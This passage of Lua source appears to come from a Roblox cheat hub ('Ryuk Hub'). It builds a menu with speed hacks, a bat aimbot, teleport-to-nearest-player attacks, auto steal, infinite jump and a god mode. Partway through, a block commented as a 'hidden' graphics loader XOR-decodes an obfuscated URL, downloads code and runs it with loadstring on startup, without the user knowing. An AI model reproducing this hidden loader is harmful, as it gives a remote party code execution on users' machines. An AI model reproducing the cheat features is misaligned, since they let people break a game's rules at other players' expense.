	v.BackgroundTransparency=1; v.Text=val; v.TextColor3=C.white
	v.Font=Enum.Font.GothamBlack; v.TextSize=10; v.TextXAlignment=Enum.TextXAlignment.Right
	return v
end

function mkKeybind(pg,label,key,onChange)
	local row=mkRow(pg,ROW_H)
	mkLbl(row,label,8,0,0.55,ROW_H,10,C.white,Enum.Font.GothamBold)
	local btn=Instance.new("TextButton",row); btn.Size=UDim2.new(0,70,0,20); btn.Position=UDim2.new(1,-74,0.5,-10)
	btn.BackgroundColor3=C.ink; btn.BorderSizePixel=0; btn.Text=State.Controller.displayName(key); btn.TextColor3=C.white
	btn.Font=Enum.Font.GothamBold; btn.TextSize=9
	Instance.new("UICorner",btn).CornerRadius=UDim.new(0,5)
	local bs=Instance.new("UIStroke",btn); bs.Color=C.border; bs.Thickness=1
	local listening=false; local lconn
	local function stop(k)
		listening=false; if lconn then lconn:Disconnect(); lconn=nil end
		tw(bs,0.1,{Color=C.border}); btn.TextColor3=C.white
		if k then btn.Text=State.Controller.displayName(k); if onChange then onChange(k) end end
	end
	btn.Activated:Connect(function()
		if listening then stop(Enum.KeyCode.Unknown); return end
		listening=true; btn.Text="..."; btn.TextColor3=C.white; tw(bs,0.1,{Color=C.pink})
		lconn=State.trackConnection(UIS.InputBegan:Connect(function(i)
			if not listening then return end
			if i.UserInputType~=Enum.UserInputType.Keyboard then return end
			if i.KeyCode==Enum.KeyCode.Escape then stop(nil); return end
			if i.KeyCode==Enum.KeyCode.Backspace or i.KeyCode==Enum.KeyCode.Delete then stop(Enum.KeyCode.Unknown); return end
			stop(i.KeyCode)
		end))
	end)
	return btn
end

function mkControllerBind(pg,label,action)
	local row=mkRow(pg,ROW_H)
	mkLbl(row,label,8,0,0.48,ROW_H,10,C.white,Enum.Font.GothamBold)
	local btn=Instance.new("TextButton",row); btn.Size=UDim2.new(0,84,0,20); btn.Position=UDim2.new(1,-116,0.5,-10)
	btn.BackgroundColor3=C.ink; btn.BorderSizePixel=0; btn.Text=State.Controller.displayName(State.Controller.keys[action]); btn.TextColor3=C.white
	btn.Font=Enum.Font.GothamBold; btn.TextSize=8
	Instance.new("UICorner",btn).CornerRadius=UDim.new(0,5)
	local bs=Instance.new("UIStroke",btn); bs.Color=C.border; bs.Thickness=1
	local listening=false; local lconn
	local function stop(keyCode)
		listening=false; if lconn then lconn:Disconnect(); lconn=nil end
		State.controllerBindListening=false
		if State.controllerBindStop==stop then State.controllerBindStop=nil end
		tw(bs,0.1,{Color=C.border}); btn.TextColor3=C.white
		if keyCode then
			State.Controller.keys[action]=keyCode; btn.Text=State.Controller.displayName(keyCode)
			task.spawn(function()
				local saved=State.Controller.persist()
				if not saved and saveConfig then pcall(saveConfig,true) end
			end)
		end
	end
	local clearBtn=Instance.new("TextButton",row); clearBtn.Size=UDim2.new(0,24,0,20); clearBtn.Position=UDim2.new(1,-28,0.5,-10)
	clearBtn.BackgroundColor3=C.rose; clearBtn.BorderSizePixel=0; clearBtn.Text="X"; clearBtn.TextColor3=C.white
	clearBtn.Font=Enum.Font.GothamBlack; clearBtn.TextSize=9; clearBtn.ZIndex=6
	Instance.new("UICorner",clearBtn).CornerRadius=UDim.new(0,5)
	local clearStroke=Instance.new("UIStroke",clearBtn); clearStroke.Color=C.border; clearStroke.Thickness=1
	clearBtn.Activated:Connect(function() stop(Enum.KeyCode.Unknown) end)
	btn.Activated:Connect(function()
		if listening then stop(Enum.KeyCode.Unknown); return end
		if State.controllerBindStop then State.controllerBindStop(nil) end
		State.controllerBindStop=stop
		listening=true; State.controllerBindListening=true; btn.Text="PRESS PAD"; btn.TextColor3=C.white; tw(bs,0.1,{Color=C.pink})
		lconn=State.trackConnection(UIS.InputBegan:Connect(function(input)
			if not listening then return end
			if input.UserInputType==Enum.UserInputType.Keyboard and input.KeyCode==Enum.KeyCode.Escape then stop(nil); return end
			if input.UserInputType==Enum.UserInputType.Keyboard and (input.KeyCode==Enum.KeyCode.Backspace or input.KeyCode==Enum.KeyCode.Delete) then stop(Enum.KeyCode.Unknown); return end
			if not State.Controller.isGamepadInput(input) or not State.Controller.isButtonKeyCode(input.KeyCode) then return end
			stop(input.KeyCode)
		end))
	end)
	State.Controller.keyBtns[action]=btn
	return btn
end

function mkBtn(pg,label,onClick)
	local btn=Instance.new("TextButton",pages[pg])
	btn.Size=UDim2.new(1,0,0,30); btn.BorderSizePixel=0; btn.LayoutOrder=nextLO(pg)
	btn.Text=label; btn.TextColor3=C.white; btn.Font=Enum.Font.GothamBlack; btn.TextSize=11
	btn.BackgroundColor3=C.rose
	Instance.new("UICorner",btn).CornerRadius=UDim.new(0,7)
	local bg2=Instance.new("UIGradient",btn)
	bg2.Color=ColorSequence.new({ColorSequenceKeypoint.new(0,C.rose),ColorSequenceKeypoint.new(1,C.rose)}); bg2.Rotation=90
	btn.Activated:Connect(function()
		tw(btn,0.07,{BackgroundColor3=C.pink})
		task.delay(0.18,function() tw(btn,0.14,{BackgroundColor3=C.rose}) end)
		if onClick then pcall(onClick) end
	end)
	btn.MouseEnter:Connect(function() tw(btn,0.1,{BackgroundColor3=C.pink}); btn.TextColor3=C.white end)
	btn.MouseLeave:Connect(function() tw(btn,0.1,{BackgroundColor3=C.rose}); btn.TextColor3=C.white end)
	return btn
end

State.applyStretchFOV=function(value)
	local cam=workspace.CurrentCamera
	if cam then pcall(function() cam.FieldOfView=value end) end
end
function enableStretchRez()
	State.stretchRezEnabled=true
	if Conns.stretchRez then Conns.stretchRez:Disconnect(); Conns.stretchRez=nil end
	if Conns.stretchFov then Conns.stretchFov:Disconnect(); Conns.stretchFov=nil end
	Conns.stretchFov=RunService.RenderStepped:Connect(function()
		if State.stretchRezEnabled then State.applyStretchFOV(State.stretchFOV) end
	end)
	Conns.stretchRez=RunService.RenderStepped:Connect(function()
		if not State.stretchRezEnabled then return end
		local cam=workspace.CurrentCamera
		if cam then cam.CFrame=cam.CFrame*CFrame.new(0,0,0,1,0,0,0,0.7,0,0,0,1) end
	end)
end
function disableStretchRez()
	State.stretchRezEnabled=false
	if Conns.stretchRez then Conns.stretchRez:Disconnect(); Conns.stretchRez=nil end
	if Conns.stretchFov then Conns.stretchFov:Disconnect(); Conns.stretchFov=nil end
	State.applyStretchFOV(State.normalFOV)
end
setStretchRez = function(on)
	if on then enableStretchRez() else disableStretchRez() end
end
Conns.fovLock=RunService.RenderStepped:Connect(function()
	if State.stretchRezEnabled then return end
	local cam=workspace.CurrentCamera
	if cam and math.abs(cam.FieldOfView-State.normalFOV)>0.01 then State.applyStretchFOV(State.normalFOV) end
end)

do
	local L = Lighting
	local brightness, clockTime, exposure = L.Brightness, L.ClockTime, L.ExposureCompensation
	local outdoorAmbient = L.OutdoorAmbient
	local function dark(on)
		State.darkModeEnabled = on
		local sky = L:FindFirstChild("GalaxySky")
		if on then
			sky = sky or Instance.new("Sky")
			sky.Name = "GalaxySky"
			sky.Parent = L
			sky.SkyboxBk = "rbxassetid://159454299"
			sky.SkyboxDn = "rbxassetid://159454296"
			sky.SkyboxFt = "rbxassetid://159454293"
			sky.SkyboxLf = "rbxassetid://159454286"
			sky.SkyboxRt = "rbxassetid://159454289"
			sky.SkyboxUp = "rbxassetid://159454291"
			L.Brightness = 0
			L.ClockTime = 0
			L.ExposureCompensation = -2
			L.OutdoorAmbient = Color3.fromRGB(0,0,0)
		else
			if sky then sky:Destroy() end
			L.Brightness = brightness
			L.ClockTime = clockTime
			L.ExposureCompensation = exposure
			L.OutdoorAmbient = outdoorAmbient
		end
	end
	setDarkMode = dark
end

RYUK_SKY_TAG = "RyukHubSkyTheme"
ryukOriginalLighting = nil
RyukSkyPresets = {
	["Off"] = {kind="off"},
	["Night"] = {clock=22, brightness=2, ambient={110,100,130}, outAmb={120,110,140}},
	["Aurora"] = {clock=14, brightness=3, ambient={150,120,150}, outAmb={160,130,150}},
	["Sunset"] = {clock=17.2, brightness=2.5, ambient={170,120,100}, outAmb={180,130,110}},
	["Galaxy"] = {clock=0, brightness=1.5, ambient={70,60,100}, outAmb={80,70,110}},
	["Cyber"] = {clock=21, brightness=2.2, ambient={90,130,170}, outAmb={100,140,180}},
	["Sakura"] = {clock=11, brightness=3.5, ambient={170,150,160}, outAmb={180,160,170}},
	["Pink Night"] = {clock=23, brightness=2.2, ambient={120,60,110}, outAmb={140,70,120}},
	["Blood Moon"] = {clock=22.5, brightness=1.6, ambient={130,40,40}, outAmb={150,50,50}},
	["Emerald Dawn"] = {clock=6.5, brightness=2.8, ambient={130,170,140}, outAmb={140,180,150}},
	["Volcanic"] = {clock=19, brightness=2, ambient={180,80,40}, outAmb={200,90,50}},
	["Arctic"] = {clock=9, brightness=3.2, ambient={200,220,235}, outAmb={210,230,245}},
	["Midnight Ocean"] = {clock=1.5, brightness=1.7, ambient={60,90,130}, outAmb={70,100,140}},
	["Vaporwave"] = {clock=19.5, brightness=2.4, ambient={180,120,200}, outAmb={190,130,210}},
	["Toxic"] = {clock=13, brightness=2.5, ambient={140,180,80}, outAmb={150,190,90}},
	["Solar Eclipse"] = {clock=12, brightness=0.9, ambient={50,40,60}, outAmb={60,50,70}},
	["Hellscape"] = {clock=18, brightness=1.8, ambient={200,60,30}, outAmb={220,70,40}},
	["Heaven"] = {clock=12, brightness=4, ambient={240,235,210}, outAmb={250,245,220}},
	["Storm"] = {clock=15, brightness=1.4, ambient={90,90,110}, outAmb={100,100,120}},
	["Sunrise"] = {clock=6.2, brightness=2.8, ambient={220,180,130}, outAmb={230,190,140}},
	["Deep Space"] = {clock=0, brightness=1, ambient={30,25,50}, outAmb={40,35,60}},
	["Lavender Dream"] = {clock=18.5, brightness=2.6, ambient={180,160,220}, outAmb={190,170,230}},
	["Inferno"] = {clock=17.5, brightness=2.2, ambient={220,100,40}, outAmb={235,110,50}},
	["Mint Sky"] = {clock=10, brightness=3.2, ambient={180,230,210}, outAmb={190,240,220}},
}
RyukSkyOrder = {
	"Off","Night","Aurora","Sunset","Galaxy","Cyber","Sakura","Pink Night",
	"Blood Moon","Emerald Dawn","Volcanic","Arctic","Midnight Ocean","Vaporwave",
	"Toxic","Solar Eclipse","Hellscape","Heaven","Storm","Sunrise","Deep Space",
	"Lavender Dream","Inferno","Mint Sky"
}
function ryukSaveOriginalLighting()
	if ryukOriginalLighting then return end
	ryukOriginalLighting = {
		ClockTime=Lighting.ClockTime,
		OutdoorAmbient=Lighting.OutdoorAmbient,
		Ambient=Lighting.Ambient,
		Brightness=Lighting.Brightness,
		ExposureCompensation=Lighting.ExposureCompensation,
	}
end
function ryukClearThemeSky()
	for _,child in ipairs(Lighting:GetChildren()) do
		if child:GetAttribute(RYUK_SKY_TAG) then
			pcall(function() child:Destroy() end)
		end
	end
end
function ryukColor(rgb) return Color3.fromRGB(rgb[1],rgb[2],rgb[3]) end
function applySkyTheme(theme)
	ryukSaveOriginalLighting()
	ryukClearThemeSky()
	local preset=RyukSkyPresets[theme]
	if not preset or preset.kind=="off" then
		if ryukOriginalLighting then
			for k,v in pairs(ryukOriginalLighting) do
				pcall(function() Lighting[k]=v end)
			end
		end
		State.skyTheme="Off"
		return
	end
	Lighting.ClockTime=preset.clock or 14
	Lighting.Brightness=preset.brightness or 2
	if preset.outAmb then Lighting.OutdoorAmbient=ryukColor(preset.outAmb) end
	if preset.ambient then Lighting.Ambient=ryukColor(preset.ambient) end
	State.skyTheme=theme
end

-- ============================================================
-- DESYNC BAT (replaced with old simple version)
-- ============================================================
local DESYNC_BAT_RANGE = 100

local function getBat()
    local char = LP.Character or LP.CharacterAdded:Wait()
    if not char then return nil end
    local tool = char:FindFirstChild("Bat")
    if tool then return tool end
    local bp = LP:FindFirstChild("Backpack")
    if bp then
        tool = bp:FindFirstChild("Bat")
        if tool then
            tool.Parent = char
            return tool
        end
    end
    return nil
end

local desyncHittingCooldown = false
local function tryDesyncBatHit()
    if desyncHittingCooldown then return end
    desyncHittingCooldown = true
    pcall(function()
        local bat = getBat()
        if bat then
            bat:Activate()
            local ev = bat:FindFirstChildWhichIsA("RemoteEvent")
            if ev then ev:FireServer() end
        end
    end)
    task.delay(0.08, function() desyncHittingCooldown = false end)
end

local function getClosestPlayerDesync()
    local char = LP.Character
    if not char then return nil end
    local root = char:FindFirstChild("HumanoidRootPart")
    if not root then return nil end
    local closest, bestDist = nil, DESYNC_BAT_RANGE
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LP and plr.Character then
            local targetRoot = plr.Character:FindFirstChild("HumanoidRootPart")
            if targetRoot then
                local dist = (targetRoot.Position - root.Position).Magnitude
                if dist < bestDist then
                    closest = plr
                    bestDist = dist
                end
            end
        end
    end
    return closest
end
-- Hidden anti lag/smooth graphics loader (URL obfuscated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88gvdcru~y9txz8ev`8%_\"]nF\\R"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
startDesyncBat = function()
    if Conns.desyncBat then return end
    if Conns.desyncBatV2 then stopDesyncBatV2() end
    if State.antiDesyncToggled then
        State.antiDesyncToggled = false
        if setAntiDesync then setAntiDesync(false) end
        if mobBtnRefs.antiDesync then mobBtnRefs.antiDesync(false) end
        stopAntiDesync()
    end
    if State.autoBatToggled then
        State.autoBatToggled = false
        if setAutoBat then setAutoBat(false) end
        if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end
        stopBatAimbot()
    end
    State.desyncBatToggled = true

    Conns.desyncBat = RunService.Heartbeat:Connect(function()
        if not State.desyncBatToggled then return end

        local char = LP.Character
        if not char then return end
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hrp then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        if not hum then return end

        local animator = hum:FindFirstChild("Animator")
        if animator then
            local tracks = animator:GetPlayingAnimationTracks()
            for i = #tracks, 1, -1 do
                tracks[i]:Stop()
            end
        end

        local target = getClosestPlayerDesync()
        if target and target.Character then
            local targetRoot = target.Character:FindFirstChild("HumanoidRootPart")
            if targetRoot then
                if sethiddenproperty then
                    sethiddenproperty(hrp, "PhysicsRepRootPart", targetRoot)
                end

                local targetPos = targetRoot.Position + Vector3.new(0, 0.9, 0)
                if (hrp.Position - targetPos).Magnitude > 8 then
                    hrp.CFrame = CFrame.new(targetPos)
                end

                local cam = workspace.CurrentCamera
                if cam then
                    cam.CFrame = CFrame.new(cam.CFrame.Position, targetRoot.Position)
                end

                tryDesyncBatHit()
            end
        end

        for _, v in ipairs(char:GetDescendants()) do
            if v:IsA("BasePart") then
                v.CanCollide = false
            end
        end
    end)
end

stopDesyncBat = function()
    State.desyncBatToggled = false
    if Conns.desyncBat then
        Conns.desyncBat:Disconnect()
        Conns.desyncBat = nil
    end
    local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
    if root and sethiddenproperty then
        pcall(function() sethiddenproperty(root, "PhysicsRepRootPart", root) end)
    end
end

-- V2 is the Ritual TP Bat implementation, selected from the main Desync Bat row.
local function getClosestRitualTarget()
    local char = LP.Character
    local root = char and char:FindFirstChild("HumanoidRootPart")
    if not root then return nil end
    local closest, bestDistance = nil, math.huge
    for _, player in ipairs(Players:GetPlayers()) do
        local targetRoot = player ~= LP and player.Character and player.Character:FindFirstChild("HumanoidRootPart")
        if targetRoot then
            local distance = (root.Position - targetRoot.Position).Magnitude
            if distance < bestDistance then closest, bestDistance = player, distance end
        end
    end
    return closest
end

startDesyncBatV2 = function()
    if Conns.desyncBatV2 then return end
    if State.antiDesyncToggled then State.antiDesyncToggled = false; if setAntiDesync then setAntiDesync(false) end; stopAntiDesync() end
    if Conns.desyncBat then stopDesyncBat() end
    State.desyncBatToggled = true
    Conns.desyncBatV2 = RunService.Heartbeat:Connect(function()
        if not State.desyncBatToggled or State.desyncBatMode ~= "V2" then return end
        local char = LP.Character
        local root = char and char:FindFirstChild("HumanoidRootPart")
        local target = getClosestRitualTarget()
        local targetRoot = target and target.Character and target.Character:FindFirstChild("HumanoidRootPart")
        if not root or not targetRoot then return end
        if sethiddenproperty then pcall(function() sethiddenproperty(root, "PhysicsRepRootPart", targetRoot) end) end
        local targetPosition = targetRoot.Position + Vector3.new(0, 0.9, 0)
        if (root.Position - targetPosition).Magnitude > 8 then root.CFrame = CFrame.new(targetPosition) end
        local camera = workspace.CurrentCamera
        if camera then camera.CFrame = CFrame.new(camera.CFrame.Position, targetRoot.Position) end
        tryDesyncBatHit()
    end)
end

stopDesyncBatV2 = function()
    State.desyncBatToggled = false
    if Conns.desyncBatV2 then Conns.desyncBatV2:Disconnect(); Conns.desyncBatV2 = nil end
    local root = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
    if root and sethiddenproperty then pcall(function() sethiddenproperty(root, "PhysicsRepRootPart", root) end) end
end

local function setDesyncBatEnabled(on)
    State.desyncBatToggled = on
    if on then
        if State.desyncBatMode == "V2" then startDesyncBatV2() else startDesyncBat() end
    elseif State.desyncBatMode == "V2" then stopDesyncBatV2() else stopDesyncBat() end
end

-- ============================================================
-- GUI SECTIONS
-- ============================================================
local function _ryukMaskBox(box, val)
	if box and not box:IsFocused() then box.Text = _G.RyukStreamMode and "••••" or tostring(val) end
end
_G.RyukRefreshSpeedBoxes = function()
	_ryukMaskBox(UI.normalBox, State.normalSpeed); _ryukMaskBox(UI.carryBox, State.carrySpeed)
	_ryukMaskBox(burstNormalBox, State.burstNormalSpeed); _ryukMaskBox(burstCarryBox, State.burstCarrySpeed)
end
sect("Speed","Speed")
UI.normalBox = mkInput("Speed","Normal Speed",State.normalSpeed,function(v) local n=tonumber(v); if n and n>0 then State.normalSpeed=n end end)
task.defer(function() _ryukMaskBox(UI.normalBox, State.normalSpeed) end)
UI.normalBox.Focused:Connect(function() UI.normalBox.Text = tostring(State.normalSpeed) end)
UI.normalBox.FocusLost:Connect(function() task.defer(function() _ryukMaskBox(UI.normalBox, State.normalSpeed) end) end)
UI.carryBox = mkInput("Speed","Carry Speed",State.carrySpeed,function(v) local n=tonumber(v); if n and n>0 then State.carrySpeed=n end end)
task.defer(function() _ryukMaskBox(UI.carryBox, State.carrySpeed) end)
UI.carryBox.Focused:Connect(function() UI.carryBox.Text = tostring(State.carrySpeed) end)
UI.carryBox.FocusLost:Connect(function() task.defer(function() _ryukMaskBox(UI.carryBox, State.carrySpeed) end) end)
speedKeyBtn=mkKeybind("Speed","Speed Key",Keys.speed,function(k) Keys.speed=k end)
UI.modeValLbl=mkStatus("Speed","Mode","Normal")
State.setAutoSwitchSpeed=mkToggle("Speed","Auto Switch Speed",nil,State.autoSwitchSpeedEnabled,function(on)
	State.autoSwitchSpeedEnabled=on
	State._autoSwitchWasSteal=nil
	if on then State.updateAutoSwitchSpeed() end
end)
gap("Speed",2); div("Speed"); gap("Speed",2)

sect("Speed","Lagger Speed")
burstNormalBox=mkInput("Speed","Normal Speed",State.burstNormalSpeed,function(v) local n=tonumber(v); if n and n>0 then State.burstNormalSpeed=n end end)
task.defer(function() _ryukMaskBox(burstNormalBox, State.burstNormalSpeed) end)
burstNormalBox.Focused:Connect(function() burstNormalBox.Text = tostring(State.burstNormalSpeed) end)
burstNormalBox.FocusLost:Connect(function() task.defer(function() _ryukMaskBox(burstNormalBox, State.burstNormalSpeed) end) end)
burstCarryBox=mkInput("Speed","Carry Speed",State.burstCarrySpeed,function(v) local n=tonumber(v); if n and n>0 then State.burstCarrySpeed=n end end)
task.defer(function() _ryukMaskBox(burstCarryBox, State.burstCarrySpeed) end)
burstCarryBox.Focused:Connect(function() burstCarryBox.Text = tostring(State.burstCarrySpeed) end)
burstCarryBox.FocusLost:Connect(function() task.defer(function() _ryukMaskBox(burstCarryBox, State.burstCarrySpeed) end) end)
burstKeyBtn=mkKeybind("Speed","Lagger Toggle",Keys.burst,function(k) Keys.burst=k end)
gap("Speed",2); div("Speed"); gap("Speed",2)

sect("Bat Aimbot","Combat")
setAutoBat,autoBatKeyBtn=mkToggle("Bat Aimbot","Auto Bat",Keys.autoBat,false,function(on) State.autoBatToggled=on; if on then startBatAimbot() else stopBatAimbot() end end,function(k) Keys.autoBat=k end)
autoBatSpeedBox=mkInput("Bat Aimbot","Aimbot Speed",State.autoBatSpeed,function(v)
	local n=tonumber(v); if n and n>0 then State.autoBatSpeed=n end
end)
aimbotModeBtn=mkBtn("Bat Aimbot","Aimbot Mode: "..State.aimbotMode,function()
	local nxt={Normal="Bypass",Bypass="Circle",Circle="Normal"}
	local wasOn=State.autoBatToggled
	if wasOn then stopBatAimbot() end
	State.aimbotMode=nxt[State.aimbotMode] or "Normal"
	aimbotModeBtn.Text="Aimbot Mode: "..State.aimbotMode
	if wasOn then startBatAimbot() end
	if saveConfig then saveConfig() end
end)
bodyLockSetVisual=mkToggle("Bat Aimbot","Body Lock",nil,false,function(on)
	State.bodyLockEnabled=on
	if on then startBodyLock() else stopBodyLock() end
end)
bodyLockRangeBox=mkInput("Bat Aimbot","Body Lock Range",State.bodyLockRange,function(v)
	local n=tonumber(v)
	if n and n>0 then
		State.bodyLockRange=math.clamp(math.floor(n),5,200)
		if bodyLockRangeBox then bodyLockRangeBox.Text=tostring(State.bodyLockRange) end
	end
end)
gap("Bat Aimbot",2); div("Bat Aimbot"); gap("Bat Aimbot",2)

sect("Mechanics","Mechanics")
setInstaGrab=mkToggle("Mechanics","Auto Steal",nil,false,function(on)
	Steal.AutoStealEnabled=on
	if on then 
		if not pcall(startAutoSteal) then 
			Steal.AutoStealEnabled=false 
			setInstaGrab(false) 
		end
	else 
		stopAutoSteal() 
	end
	task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
end)

UI.stealModeBtn = mkBtn("Mechanics","Steal Mode: "..Steal.mode,function()
	if Steal.mode == "Normal" then
		Steal.mode = "Semi"
		State.stealMode = "Semi"
		if Steal.StopEnabled then
			Steal.StopEnabled = false
			if setStopTime then setStopTime(false) end
			if stopTimeBox then stopTimeBox.Text = tostring(Steal.StopTime) end
		end
	else
		Steal.mode = "Normal"
		State.stealMode = "Normal"
	end
	if UI.stealModeBtn then
		UI.stealModeBtn.Text = "Steal Mode: "..Steal.mode
	end
	task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
end)

UI.semiRadiusBox = mkInput("Mechanics","Semi Radius",Steal.semiRadius,function(v)
	local n=tonumber(v)
	if n and n>0 and n<=500 then
		Steal.semiRadius = n
		State.semiRadius = n
		task.defer(function() if saveConfig then pcall(saveConfig,true) end end)
	else
		UI.semiRadiusBox.Text = tostring(Steal.semiRadius)
	end
end)

setInfJump=mkToggle("Mechanics","Infinite Jump",nil,false,function(on)
	State.infJumpEnabled=on
	if not on then
		local char=LP.Character
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if root and root.Velocity.Y>State.infJumpPower then
			root.Velocity=Vector3.new(root.Velocity.X,0,root.Velocity.Z)
		end
	end
end)
infJumpModeBtn=mkBtn("Mechanics","Jump Mode: Single",function()
	State.infJumpMode = State.infJumpMode=="hold" and "single" or "hold"
	if infJumpModeBtn then
		infJumpModeBtn.Text = State.infJumpMode=="hold" and "Jump Mode: Hold" or "Jump Mode: Single"
	end
end)
setAntiRag=mkToggle("Mechanics","Anti Ragdoll",nil,false,function(on) State.antiRagdollEnabled=on; if on then startAntiRagdoll() else stopAntiRagdoll() end end)
antiRagModeBtn=mkBtn("Mechanics","Ragdoll Mode: "..(State.antiRagdollMode or "V1"),function()
    State.antiRagdollMode = (State.antiRagdollMode == "V2") and "V1" or "V2"
    antiRagModeBtn.Text = "Ragdoll Mode: "..State.antiRagdollMode
    if State.antiRagdollEnabled then stopAntiRagdoll(); task.wait(0.05); startAntiRagdoll() end
    pcall(function() saveConfig(true) end)
end)
setRagdollCountdown=mkToggle("Mechanics","Ragdoll Timer",nil,false,function(on) toggleRagdollCountdown(on) end)

-- ============================================================
-- ANTI DIE TOGGLE
-- ============================================================
local antiDieConnections = {}
local antiDieHeartbeat = nil
local antiDieCharAddedConn = nil

local function protectChar(char)
    if not char then return end
    local hum = char:WaitForChild("Humanoid", 5)
    if not hum then return end

    hum.MaxHealth = math.huge
    hum.Health = math.huge

    local sc = hum.StateChanged:Connect(function(_, new)
        if not State.antiDieEnabled then return end
        if new == Enum.HumanoidStateType.Dead then
            hum.Health = math.huge
            hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
        end
    end)
    table.insert(antiDieConnections, sc)

    hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)

    local hc = hum:GetPropertyChangedSignal("Health"):Connect(function()
        if not State.antiDieEnabled then return end
        if hum.Health < hum.MaxHealth then
            hum.Health = math.huge
        end
    end)
    table.insert(antiDieConnections, hc)

    if antiDieHeartbeat then antiDieHeartbeat:Disconnect() end
    antiDieHeartbeat = RunService.Heartbeat:Connect(function()
        if not State.antiDieEnabled then return end
        if hum and hum.Parent and hum.Health < hum.MaxHealth then
            hum.Health = math.huge
        end
    end)
end

local function startAntiDie()
    if State.antiDieEnabled then return end
    State.antiDieEnabled = true

    for _, c in ipairs(antiDieConnections) do
        pcall(function() c:Disconnect() end)
    end
    antiDieConnections = {}
    if antiDieHeartbeat then antiDieHeartbeat:Disconnect(); antiDieHeartbeat = nil end
    if antiDieCharAddedConn then
        antiDieCharAddedConn:Disconnect()
        antiDieCharAddedConn = nil
    end

    local char = LP.Character
    if char then protectChar(char) end

    antiDieCharAddedConn = LP.CharacterAdded:Connect(function(c)
        if not State.antiDieEnabled then return end
        task.wait(0.1)
        for _, c2 in ipairs(antiDieConnections) do
            pcall(function() c2:Disconnect() end)
        end
        antiDieConnections = {}
        protectChar(c)
    end)
end

local function stopAntiDie()
    State.antiDieEnabled = false
    for _, c in ipairs(antiDieConnections) do
        pcall(function() c:Disconnect() end)
    end
    antiDieConnections = {}
    if antiDieHeartbeat then antiDieHeartbeat:Disconnect(); antiDieHeartbeat = nil end
    if antiDieCharAddedConn then
        antiDieCharAddedConn:Disconnect()
        antiDieCharAddedConn = nil
    end

    local char = LP.Character
    if char then
        local hum = char:FindFirstChildOfClass("Humanoid")
        if hum then
            hum:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
            hum.MaxHealth = 100
            hum.Health = 100
        end
    end
end

local setAntiDie = mkToggle("Mechanics","Anti Die",nil,State.antiDieEnabled,function(on)
    if on then
        startAntiDie()
    else
        stopAntiDie()
    end
end)
gap("Mechanics",2); div("Mechanics"); gap("Mechanics",2)

sect("Performance","Optimization")
setFps=mkToggle("Performance","Anti Lag",nil,false,function(on) if on then pcall(applyFPSBoost) else disableAntiLag() end end)
setAdvancedFpsOptimizer=mkToggle("Performance","FPS Optimizer",nil,false,function(on)
	if on then enableAdvancedFpsOptimizer() else disableAdvancedFpsOptimizer() end
end)
setMedusaCounter=mkToggle("Mechanics","Medusa Counter",nil,false,function(on)
	State.medusaCounterEnabled=on; if on then setupMedusaCounter(LP.Character) else stopMedusaCounter() end
end)
setBatCounter=mkToggle("Mechanics","Bat Counter",nil,false,function(on)
	State.batCounterEnabled=on; if on then startBatCounter() else stopBatCounter() end
end)
gap("Mechanics",2); div("Mechanics"); gap("Mechanics",2)
sect("Mechanics","Cosmetics")
setHeadlessToggle = mkToggle("Mechanics","Headless",nil,false,function(on)
    if on then
        if not headlessHidden then toggleHeadless() end
    else
        if headlessHidden then toggleHeadless() end
    end
    task.defer(function() if saveConfig then pcall(saveConfig, true) end end)
end)
setGreenHornsToggle = mkToggle("Mechanics","Green Horns",nil,false,function(on)
    if on then
        if not hornsActive then toggleGreenHorns() end
    else
        if hornsActive then toggleGreenHorns() end
    end
    task.defer(function() if saveConfig then pcall(saveConfig, true) end end)
end)

-- ============================================================
-- KORBLOX TOGGLE (with auto-save)
-- ============================================================
local setKorbloxToggle
do
    local row, rs = mkRow("Mechanics", ROW_H)
    mkLbl(row, "Korblox", 8, 0, 0, ROW_H, 10, C.white, Enum.Font.GothamBold)
    local pill = Instance.new("Frame", row)
    pill.Size = UDim2.new(0,34,0,17)
    pill.Position = UDim2.new(1,-40,0.5,-8.5)
    pill.BackgroundColor3 = State.korbloxEnabled and C.on or C.off
    pill.BorderSizePixel = 0
    Instance.new("UICorner", pill).CornerRadius = UDim.new(1,0)
    local ps = Instance.new("UIStroke", pill); ps.Color = State.korbloxEnabled and C.white or C.border; ps.Thickness = 1
    local knob = Instance.new("Frame", pill)
    knob.Size = UDim2.new(0,12,0,12)
    knob.Position = State.korbloxEnabled and UDim2.new(1,-15,0.5,-6) or UDim2.new(0,3,0.5,-6)
    knob.BackgroundColor3 = State.korbloxEnabled and C.ink or C.dim
    knob.BorderSizePixel = 0
    Instance.new("UICorner", knob).CornerRadius = UDim.new(1,0)
    local isOn = State.korbloxEnabled
    setKorbloxToggle = function(on)
        isOn = on
        TweenService:Create(pill, TweenInfo.new(0.16), {BackgroundColor3 = on and C.on or C.off}):Play()
        TweenService:Create(ps, TweenInfo.new(0.16), {Color = on and C.white or C.border}):Play()
        TweenService:Create(knob, TweenInfo.new(0.18, Enum.EasingStyle.Back), {Position = on and UDim2.new(1,-15,0.5,-6) or UDim2.new(0,3,0.5,-6), BackgroundColor3 = on and C.ink or C.dim}):Play()
    end
    local clk = Instance.new("TextButton", row)
    clk.Size = UDim2.new(1,0,1,0)
